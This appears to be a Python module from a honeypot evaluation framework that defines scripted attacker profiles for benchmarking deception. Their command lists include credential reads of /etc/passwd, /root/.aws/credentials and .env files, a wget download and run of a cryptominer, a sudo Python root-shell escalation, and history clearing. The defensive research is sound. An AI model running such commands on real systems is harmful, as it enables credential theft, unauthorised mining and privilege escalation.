"""Simulated Adversary Profiles for Benchmarking and Evaluation.

Models realistic threat actors ranging from automated scanning bots to
advanced persistent fingerprint-seeking red-teamers.
"""

from __future__ import annotations
import random
from typing import List, Optional, Tuple, Dict, Any


class BaseAdversary:
    """Base class for synthetic attackers interacting with the honeypot."""

    def __init__(self, name: str, skill_level: float = 0.5):
        self.name = name
        self.skill_level = skill_level
        self.step_idx = 0
        self.suspicion = 0.0
        self.fingerprinted = False
        self.has_exited = False

    def next_command(self, last_response: str, last_action: int) -> Optional[str]:
        raise NotImplementedError

    def reset(self) -> None:
        self.step_idx = 0
        self.suspicion = 0.0
        self.fingerprinted = False
        self.has_exited = False


class ScannerBot(BaseAdversary):
    """Automated bot scanning for default credentials and rudimentary system info."""

    def __init__(self):
        super().__init__(name="Scanner Bot", skill_level=0.1)
        self.scripted_commands = [
            "uname -a",
            "cat /proc/version",
            "whoami",
            "id",
            "cat /etc/passwd",
            "exit",
        ]

    def next_command(self, last_response: str, last_action: int) -> Optional[str]:
        if self.has_exited or self.step_idx >= len(self.scripted_commands):
            return None

        # If static default with zero delay, bot executes quickly and exits
        cmd = self.scripted_commands[self.step_idx]
        self.step_idx += 1
        if cmd == "exit":
            self.has_exited = True
        return cmd


class ScriptKiddie(BaseAdversary):
    """Amateur attacker attempting automated exploitation and miners."""

    def __init__(self):
        super().__init__(name="Script Kiddie", skill_level=0.3)
        self.commands_pool = [
            "whoami",
            "id",
            "ls -la",
            "cat /etc/passwd",
            "sudo -l",
            "wget http://cdn-update.org/miner.sh",
            "chmod +x miner.sh",
            "./miner.sh",
            "crontab -l",
            "ps aux",
            "exit",
        ]

    def next_command(self, last_response: str, last_action: int) -> Optional[str]:
        if self.has_exited or self.step_idx >= len(self.commands_pool):
            return None

        # If elevation mock action was chosen, script kiddie attempts privilege escalation immediately!
        if last_action == 3 and "NOPASSWD" in last_response:
            self.step_idx += 1
            return "sudo /usr/bin/python3 -c 'import os; os.system(\"/bin/bash\")'"

        cmd = self.commands_pool[self.step_idx]
        self.step_idx += 1
        if cmd == "exit":
            self.has_exited = True
        return cmd


class AdvancedReconActor(BaseAdversary):
    """Sophisticated attacker actively looking for honeypot artifacts & virtualization markers."""

    def __init__(self):
        super().__init__(name="Advanced Recon Actor", skill_level=0.9)
        self.phase = "recon"
        self.probe_count = 0

    def next_command(self, last_response: str, last_action: int) -> Optional[str]:
        if self.has_exited or self.step_idx > 30:
            return None

        self.step_idx += 1

        # Check for static honeypot giveaways:
        # In a static honeypot (action 0), responses arrive with 0 delay and no OS edge cases
        if last_action == 0 and self.step_idx > 3:
            # Static honeypot detected!
            self.suspicion += 0.30
        elif last_action in (1, 5):  # Delay or realistic error
            # Believes it is an authentic sluggish production server
            self.suspicion = max(0.0, self.suspicion - 0.20)

        # Attacker decision to abort
        if self.suspicion >= 0.70:
            self.fingerprinted = True
            self.has_exited = True
            return "exit"

        # Adaptive exploration sequence
        if self.step_idx == 1:
            return "uname -a"
        elif self.step_idx == 2:
            return "cat /proc/cpuinfo"
        elif self.step_idx == 3:
            return "systemd-detect-virt 2>/dev/null || cat /proc/uptime"
        elif self.step_idx == 4:
            return "ls -la"
        elif self.step_idx == 5:
            return "ps aux"
        elif self.step_idx == 6:
            return "netstat -tuln"
        elif self.step_idx == 7:
            return "env"
        elif self.step_idx == 8:
            return "cat /etc/hosts"
        elif self.step_idx == 9:
            return "find / -perm -4000 2>/dev/null"
        elif self.step_idx == 10:
            return "cat /root/.bash_history"
        elif "credentials" in last_response or ".env" in last_response:
            return "cat /root/.aws/credentials"
        elif self.step_idx < 20:
            return random.choice(["w", "last", "ip a", "cat /etc/issue", "crontab -l"])
        else:
            self.has_exited = True
            return "exit"


class StealthInfiltrator(BaseAdversary):
    """Targeted attacker seeking cloud keys, DB configurations, and exfiltration."""

    def __init__(self):
        super().__init__(name="Stealth Infiltrator", skill_level=0.8)
        self.discovered_targets: List[str] = []

    def next_command(self, last_response: str, last_action: int) -> Optional[str]:
        if self.has_exited or self.step_idx > 25:
            return None

        self.step_idx += 1

        # Check if decoy injection placed credentials
        if ".aws" in last_response:
            return "cat /root/.aws/credentials"
        if ".env" in last_response:
            return "cat /var/www/html/.env"
        if "customer_data" in last_response:
            return "cat customer_data_export_2026.csv | head -n 5"

        stealth_cmds = [
            "id",
            "pwd",
            "ls -la",
            "find / -name '*.env' 2>/dev/null",
            "find /root -type f 2>/dev/null",
            "cat /etc/passwd",
            "netstat -tuln",
            "history -c",
            "exit"
        ]
        cmd = stealth_cmds[min(self.step_idx - 1, len(stealth_cmds) - 1)]
        if cmd == "exit":
            self.has_exited = True
        return cmd


def get_adversary_pool() -> List[BaseAdversary]:
    """Return an instantiated set of diverse adversary profiles."""
    return [ScannerBot(), ScriptKiddie(), AdvancedReconActor(), StealthInfiltrator()]
